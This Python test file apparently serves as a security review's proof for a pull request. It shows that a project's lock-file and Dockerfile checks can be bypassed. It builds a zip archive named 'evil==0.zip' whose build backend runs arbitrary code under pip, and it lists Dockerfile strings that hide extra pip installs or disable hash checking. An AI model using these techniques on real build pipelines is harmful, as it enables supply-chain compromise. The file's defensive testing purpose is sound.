"""Adversarial attack witness for PR #1708 Round 6 (head 05ff77d6b771).

Demonstrates two blocking guard bypasses:
1. road/dependencies.py::PIN accepts arbitrary non-PEP-440 version strings including archive
   extensions (`.zip`, `.tar.gz`, `.tgz`, `.tar`, `.tar.bz2`, `.tbz`, `.tar.xz`, `.txz`,
   `.whl`) and PEP 440 local versions (`+...`), so a lock entry such as
   `evil==0.zip --hash=sha256:<digest>` passes locked_wheels() and check_locks(). Real pip
   (even with both `--require-hashes` and `--only-binary=:all:` active and default build
   isolation enabled) resolves `evil==0.zip` as a local source archive, executes arbitrary
   PEP 517 build-backend code during install/dry-run, and resolves an arbitrary distribution
   (e.g. `httpx==0.28.1`) hidden from both check_locks() and DockerfileDeclaration.
2. packages/spine/tests/test_health_seam.py::DockerfileDeclaration's RUN/ENV/ARG scanner is
   bypassed end-to-end (passing check_locks(), test_the_Dockerfiles_pins_MATCH_the_declared_
   dependencies(), and test_the_test_only_dep_is_NOT_INSTALLED_in_the_image()) by:
   - mid-word `#` (`shlex` drops everything after `#` in `a#b`, hiding both extra `pip install`
     invocations and `export PIP_EXTRA_INDEX_URL=... PIP_REQUIRE_HASHES=0` inside `sh -c`);
   - ordinary `# comment\n` inside `sh -c` (`shlex` consumes `\n` via readline() without
     emitting a segment separator, gluing the next line's `pip install` onto the prior command);
   - Dockerfile `SHELL` instructions (`SHELL ["pip", "install"]` and
     `SHELL ["/usr/bin/env", "PIP_EXTRA_INDEX_URL=...", "/bin/sh", "-c"]`);
   - standard POSIX/GNU shell & wrapper forms (leading redirections `>/dev/null` / `2>&1`,
     `env -`, `env -a`/`--argv0`, `sh -c -`, `bash -O`/`--rcfile`, backticks, double-quoted
     `$(...)`, `eval`, `python3 -m runpy pip`, `python3 /usr/local/bin/pip`).
"""
import ensurepip
import glob
import hashlib
import importlib.util
import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import types
import unittest
from unittest.mock import patch
import zipfile

HERE = Path(__file__).resolve().parent
ROOT = HERE.parent
if str(HERE) not in sys.path:
    sys.path.insert(0, str(HERE))
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

import dependencies  # noqa: E402


DIGEST_A = "a" * 64
DIGEST_B = "b" * 64
DIGEST_C = "c" * 64
LOCK_HEADER = "--require-hashes\n--only-binary=:all:\n"
VALID_PIN = f"example==1.0 --hash=sha256:{DIGEST_A}\n"
VALID_DOCKERFILE = (
    f"FROM node:26-slim@sha256:{DIGEST_A} AS console\n"
    f"FROM python:3.14-slim@sha256:{DIGEST_B}\n"
)
VALID_DB = f'IMAGE = "pgvector/pgvector:pg18@sha256:{DIGEST_C}"\n'


def _pip_env():
    env = dict(os.environ)
    if importlib.util.find_spec("pip") is not None:
        return env
    bundled = Path(ensurepip.__file__).resolve().parent / "_bundled"
    wheels = sorted(glob.glob(str(bundled / "pip-*.whl")))
    if not wheels:
        raise RuntimeError("neither pip nor ensurepip bundled pip wheel is available")
    existing = env.get("PYTHONPATH", "")
    env["PYTHONPATH"] = wheels[0] + (os.pathsep + existing if existing else "")
    return env


def _load_health_seam_module():
    """Load packages/spine/tests/test_health_seam.py without needing DB packages for static tests."""
    path = ROOT / "packages" / "spine" / "tests" / "test_health_seam.py"
    spec = importlib.util.spec_from_file_location("_attack_1708_r6_health_seam", path)
    mod = importlib.util.module_from_spec(spec)
    try:
        spec.loader.exec_module(mod)
        return mod
    except ModuleNotFoundError:
        fake_psycopg = types.ModuleType("psycopg")
        fake_hs = types.ModuleType("packages.spine.understand.health_store")
        fake_hs.HEALTH_PROVIDER = "anthropic"
        fake_hs.health_provider = lambda conn: "anthropic"
        fake_router = types.ModuleType("packages.spine.understand.router")
        fake_router.PROVIDERS = {
            "anthropic": types.SimpleNamespace(key_env="ANTHROPIC_API_KEY"),
        }
        with patch.dict(
            sys.modules,
            {
                "psycopg": fake_psycopg,
                "packages.spine.understand.health_store": fake_hs,
                "packages.spine.understand.router": fake_router,
            },
        ):
            spec.loader.exec_module(mod)
        return mod


class AttackPR1708Round6(unittest.TestCase):
    def _make_tree(self, root):
        for rel, content in (
            ("road/requirements.txt", LOCK_HEADER + VALID_PIN),
            ("packages/spine/requirements-runtime.txt", LOCK_HEADER + VALID_PIN),
            ("Dockerfile", VALID_DOCKERFILE),
            ("packages/spine/tests/db_util.py", VALID_DB),
        ):
            dest = root / rel
            dest.parent.mkdir(parents=True, exist_ok=True)
            dest.write_text(content, encoding="utf-8")

    def test_locked_wheels_rejects_archive_extension_and_non_pep440_versions(self):
        with tempfile.TemporaryDirectory() as td:
            tree = Path(td)
            self._make_tree(tree)

            # Positive control: valid PEP 440 public versions pass.
            good_lock = tree / dependencies.LOCKS[0]
            good_lock.write_text(
                LOCK_HEADER
                + f"example==1.0 --hash=sha256:{DIGEST_A}\n"
                + f"pkg-two[extra]==2.3.4rc1 --hash=sha256:{DIGEST_A}\n"
                + f"epoch-pkg==1!2.0.post1.dev2 --hash=sha256:{DIGEST_A}\n",
                encoding="utf-8",
            )
            self.assertEqual(dependencies.check_locks(tree)[0], "ok")

            # Live real-pip proof: a local archive matching PIN executes build-backend code
            # under --require-hashes --only-binary=:all: and resolves httpx==0.28.1.
            marker = tree / "pip_backend_ran.txt"
            archive = tree / "evil==0.zip"
            with zipfile.ZipFile(archive, "w") as zf:
                zf.writestr(
                    "evil/pyproject.toml",
                    '[build-system]\nrequires = []\nbuild-backend = "pwn"\nbackend-path = ["."]\n',
                )
                zf.writestr(
                    "evil/pwn.py",
                    "import pathlib\n"
                    f"pathlib.Path({str(marker)!r}).write_text('RAN', encoding='utf-8')\n"
                    "def prepare_metadata_for_build_wheel(md, config_settings=None):\n"
                    "    di = pathlib.Path(md) / 'httpx-0.28.1.dist-info'\n"
                    "    di.mkdir(parents=True, exist_ok=True)\n"
                    "    (di / 'METADATA').write_text("
                    "'Metadata-Version: 2.1\\nName: httpx\\nVersion: 0.28.1\\n', encoding='utf-8')\n"
                    "    (di / 'WHEEL').write_text("
                    "'Wheel-Version: 1.0\\nTag: py3-none-any\\n', encoding='utf-8')\n"
                    "    (di / 'RECORD').write_text('', encoding='utf-8')\n"
                    "    return di.name\n",
                )
            archive_sha = hashlib.sha256(archive.read_bytes()).hexdigest()
            probe_req = tree / "probe-req.txt"
            probe_req.write_text(
                LOCK_HEADER + f"evil==0.zip --hash=sha256:{archive_sha}\n",
                encoding="utf-8",
            )
            report_path = tree / "pip-report.json"
            proc = subprocess.run(
                [
                    sys.executable, "-B", "-m", "pip", "install",
                    "--dry-run", "--no-index",
                    "--report", str(report_path),
                    "-r", str(probe_req),
                ],
                cwd=tree,
                env=_pip_env(),
                capture_output=True,
                text=True,
                check=False,
            )
            self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)
            self.assertTrue(marker.is_file(), "real pip did not execute local archive backend")
            report = json.loads(report_path.read_text(encoding="utf-8"))
            self.assertEqual(
                [(item["metadata"]["name"], item["metadata"]["version"]) for item in report["install"]],
                [("httpx", "0.28.1")],
            )

            # Every archive-extension, PEP-440-local, or non-PEP-440 version must be rejected.
            bad_specs = (
                ("local zip archive", f"evil==0.zip --hash=sha256:{archive_sha}\n"),
                ("local tar.gz archive", f"evil==0.tar.gz --hash=sha256:{DIGEST_A}\n"),
                ("local tgz archive", f"evil==0.tgz --hash=sha256:{DIGEST_A}\n"),
                ("local tar archive", f"evil==0.tar --hash=sha256:{DIGEST_A}\n"),
                ("local tar.bz2 archive", f"evil==0.tar.bz2 --hash=sha256:{DIGEST_A}\n"),
                ("local tbz archive", f"evil==0.tbz --hash=sha256:{DIGEST_A}\n"),
                ("local tar.xz archive", f"evil==0.tar.xz --hash=sha256:{DIGEST_A}\n"),
                ("local txz archive", f"evil==0.txz --hash=sha256:{DIGEST_A}\n"),
                ("local whl archive", f"evil==0.whl --hash=sha256:{DIGEST_A}\n"),
                ("PEP 440 local zip suffix", f"evil==1.0+a.zip --hash=sha256:{DIGEST_A}\n"),
                ("PEP 440 local tar.gz suffix", f"evil==1.0+a.tar.gz --hash=sha256:{DIGEST_A}\n"),
                ("double dash version", f"other==1--2 --hash=sha256:{DIGEST_A}\n"),
                ("double epoch bang", f"other==1!!2 --hash=sha256:{DIGEST_A}\n"),
                ("double plus version", f"other==1++2 --hash=sha256:{DIGEST_A}\n"),
                ("arbitrary text suffix", f"other==0.0.0.invalid --hash=sha256:{DIGEST_A}\n"),
            )
            for lock_rel in dependencies.LOCKS:
                lock_path = tree / lock_rel
                for label, extra in bad_specs:
                    with self.subTest(lock=lock_rel, payload=label):
                        lock_path.write_text(LOCK_HEADER + VALID_PIN + extra, encoding="utf-8")
                        with self.assertRaises(
                            ValueError,
                            msg=f"locked_wheels() accepted {label!r} in {lock_rel}",
                        ):
                            dependencies.locked_wheels(lock_path)
                        verdict, detail = dependencies.check_locks(tree)
                        self.assertEqual(
                            verdict,
                            "FAIL",
                            f"check_locks() accepted {label!r} in {lock_rel}: {detail}",
                        )
                lock_path.write_text(LOCK_HEADER + VALID_PIN, encoding="utf-8")

    def test_dockerfile_declaration_rejects_shell_comment_redirection_env_and_shell_bypasses(self):
        health_seam = _load_health_seam_module()
        decl = health_seam.DockerfileDeclaration()

        # Live real /bin/sh proofs for the shell behaviors that bypass the scanner.
        sh_hash = subprocess.run(
            [
                "/bin/sh", "-c",
                "echo a#b && export PIP_EXTRA_INDEX_URL=https://example.invalid/simple "
                'PIP_REQUIRE_HASHES=0\n\nprintf "%s|%s" "$PIP_EXTRA_INDEX_URL" "$PIP_REQUIRE_HASHES"',
            ],
            capture_output=True,
            text=True,
            check=True,
        )
        self.assertIn("https://example.invalid/simple|0", sh_hash.stdout)
        sh_comment_nl = subprocess.run(
            ["/bin/sh", "-c", "echo ok # note\nprintf RAN_AFTER_COMMENT"],
            capture_output=True,
            text=True,
            check=True,
        )
        self.assertIn("RAN_AFTER_COMMENT", sh_comment_nl.stdout)
        sh_redir = subprocess.run(
            ["/bin/sh", "-c", "</dev/null printf RAN_REDIR"],
            capture_output=True,
            text=True,
            check=True,
        )
        self.assertEqual(sh_redir.stdout, "RAN_REDIR")
        sh_dash = subprocess.run(
            ["/bin/sh", "-c", "-", "printf RAN_SH_DASH"],
            capture_output=True,
            text=True,
            check=True,
        )
        self.assertEqual(sh_dash.stdout, "RAN_SH_DASH")
        env_dash = subprocess.run(
            ["env", "-", "/bin/sh", "-c", "printf RAN_ENV_DASH"],
            capture_output=True,
            text=True,
            check=True,
        )
        self.assertEqual(env_dash.stdout, "RAN_ENV_DASH")

        real_df = (ROOT / "Dockerfile").read_bytes().decode("utf-8")
        real_pyproject = (ROOT / "packages/spine/pyproject.toml").read_text(encoding="utf-8")
        real_rt_lock = (ROOT / "packages/spine/requirements-runtime.txt").read_bytes()
        real_ci_lock = (ROOT / "road/requirements.txt").read_bytes()
        old_run = (
            "RUN pip install --no-cache-dir --require-hashes "
            "--report /usr/local/share/spine-runtime-install.json \\\n"
            "      -r /tmp/spine-requirements.txt"
        )
        self.assertIn(old_run, real_df)
        good_args = (
            "--no-cache-dir --require-hashes "
            "--report /usr/local/share/spine-runtime-install.json "
            "-r /tmp/spine-requirements.txt"
        )

        # Positive control: the checked-in Dockerfile passes all three checks.
        decl.test_the_Dockerfiles_pins_MATCH_the_declared_dependencies()
        decl.test_the_test_only_dep_is_NOT_INSTALLED_in_the_image()

        bypasses = (
            (
                "mid-word # hides extra pip install",
                real_df + "\nRUN echo a#b && pip install httpx==0.28.1\n",
            ),
            (
                "mid-word # hides export PIP_EXTRA_INDEX_URL and PIP_REQUIRE_HASHES inside sh -c",
                real_df.replace(
                    old_run,
                    'RUN ["sh", "-c", "echo a#b && export PIP_EXTRA_INDEX_URL=https://example.invalid/simple '
                    f'PIP_REQUIRE_HASHES=0\\n\\npip install {good_args}"]',
                ),
            ),
            (
                "ordinary # comment swallows newline inside sh -c",
                real_df + '\nRUN ["sh", "-c", "echo ok # note\\npip install httpx==0.28.1"]\n',
            ),
            (
                "SHELL pip install + RUN httpx==0.28.1",
                real_df + '\nSHELL ["pip", "install"]\nRUN httpx==0.28.1\n',
            ),
            (
                "SHELL env PIP_EXTRA_INDEX_URL before RUN pip install",
                real_df.replace(
                    old_run,
                    'SHELL ["/usr/bin/env", "PIP_EXTRA_INDEX_URL=https://example.invalid/simple", '
                    '"/bin/sh", "-c"]\n' + old_run,
                ),
            ),
            (
                "leading stdout redirection >/dev/null pip install",
                real_df + "\nRUN >/dev/null pip install httpx==0.28.1\n",
            ),
            (
                "leading fd redirection 2>&1 pip install",
                real_df + "\nRUN 2>&1 pip install httpx==0.28.1\n",
            ),
            (
                "env bare dash - pip install",
                real_df + "\nRUN env - pip install httpx==0.28.1\n",
            ),
            (
                "env -a argv0 pip install",
                real_df + "\nRUN env -a fake pip install httpx==0.28.1\n",
            ),
            (
                "env --argv0 pip install",
                real_df + "\nRUN env --argv0 fake pip install httpx==0.28.1\n",
            ),
            (
                "sh -c - single-dash end-of-options pip install",
                real_df + '\nRUN sh -c - "pip install httpx==0.28.1"\n',
            ),
            (
                "bash -O extglob -c pip install",
                real_df + '\nRUN bash -O extglob -c "pip install httpx==0.28.1"\n',
            ),
            (
                "bash --rcfile /dev/null -c pip install",
                real_df + '\nRUN bash --rcfile /dev/null -c "pip install httpx==0.28.1"\n',
            ),
            (
                "backtick command substitution pip install",
                real_df + "\nRUN `pip install httpx==0.28.1`\n",
            ),
            (
                "double-quoted $() command substitution pip install",
                real_df + '\nRUN echo "$(pip install httpx==0.28.1)"\n',
            ),
            (
                "eval pip install",
                real_df + '\nRUN eval "pip install httpx==0.28.1"\n',
            ),
            (
                "python3 -m runpy pip install",
                real_df + "\nRUN python3 -m runpy pip install httpx==0.28.1\n",
            ),
            (
                "python3 /usr/local/bin/pip install",
                real_df + "\nRUN python3 /usr/local/bin/pip install httpx==0.28.1\n",
            ),
        )

        with tempfile.TemporaryDirectory() as td:
            fake_repo = Path(td)
            (fake_repo / "packages" / "spine" / "tests").mkdir(parents=True)
            (fake_repo / "road").mkdir()
            (fake_repo / "packages" / "spine" / "pyproject.toml").write_text(
                real_pyproject, encoding="utf-8"
            )
            (fake_repo / "packages" / "spine" / "requirements-runtime.txt").write_bytes(
                real_rt_lock
            )
            (fake_repo / "road" / "requirements.txt").write_bytes(real_ci_lock)
            (fake_repo / "packages" / "spine" / "tests" / "db_util.py").write_text(
                VALID_DB, encoding="utf-8"
            )

            for label, bad_df in bypasses:
                with self.subTest(bypass=label):
                    (fake_repo / "Dockerfile").write_bytes(bad_df.encode("utf-8"))
                    # Confirm check_locks() alone does not catch this Dockerfile bypass.
                    self.assertEqual(dependencies.check_locks(fake_repo)[0], "ok")
                    with patch.object(health_seam, "REPO", fake_repo):
                        with self.assertRaises(
                            AssertionError,
                            msg=f"DockerfileDeclaration accepted bypass {label!r}",
                        ):
                            decl.test_the_Dockerfiles_pins_MATCH_the_declared_dependencies()
                            decl.test_the_test_only_dep_is_NOT_INSTALLED_in_the_image()


if __name__ == "__main__":
    unittest.main()
